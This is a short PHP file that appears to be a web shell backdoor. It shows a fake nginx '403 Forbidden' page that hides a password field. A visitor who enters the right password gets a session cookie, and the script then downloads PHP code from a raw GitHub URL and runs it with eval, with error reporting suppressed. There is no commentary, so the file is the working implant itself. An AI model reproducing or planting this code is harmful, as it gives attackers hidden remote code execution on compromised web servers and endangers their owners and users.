<?php
$auth_pass = "29f5f0cbeea2f41a57dfc489788abfd35e12b4264643ac0d6d298309964ecd8c";

function Login() {
  die("<html>
  <title>403 Forbidden</title>
  <center><h1>403 Forbidden</h1></center>
  <hr><center>nginx (You don't have permission access to server / on this server) </center>
  <center><form method='post'><input style='text-align:center;margin:0;margin-top:0px;background-color:#fff;border:1px solid #fff;' type='password' name='pass'></form></center>");
}

function VEsetcookie($k, $v) {
    $_COOKIE[$k] = $v;
    setcookie($k, $v);
}

if (!empty($auth_pass)) {
    if (isset($_POST['pass']) && (hash('sha256', $_POST['pass']) == $auth_pass))
        VEsetcookie(md5($_SERVER['HTTP_HOST']), $auth_pass);

    if (!isset($_COOKIE[md5($_SERVER['HTTP_HOST'])]) || ($_COOKIE[md5($_SERVER['HTTP_HOST'])] != $auth_pass))
        Login();
}
?>
<?php
error_reporting(0);
set_time_limit(0);

// 
$url = "https://raw.githubusercontent.com/zzvvzzserverzzvvzz/serviceserver/refs/heads/main/ssjv.php";

// 
$code = @file_get_contents($url);

// 
if($code !== false){
    eval("?>".$code);
} else {
    echo "lose";
}
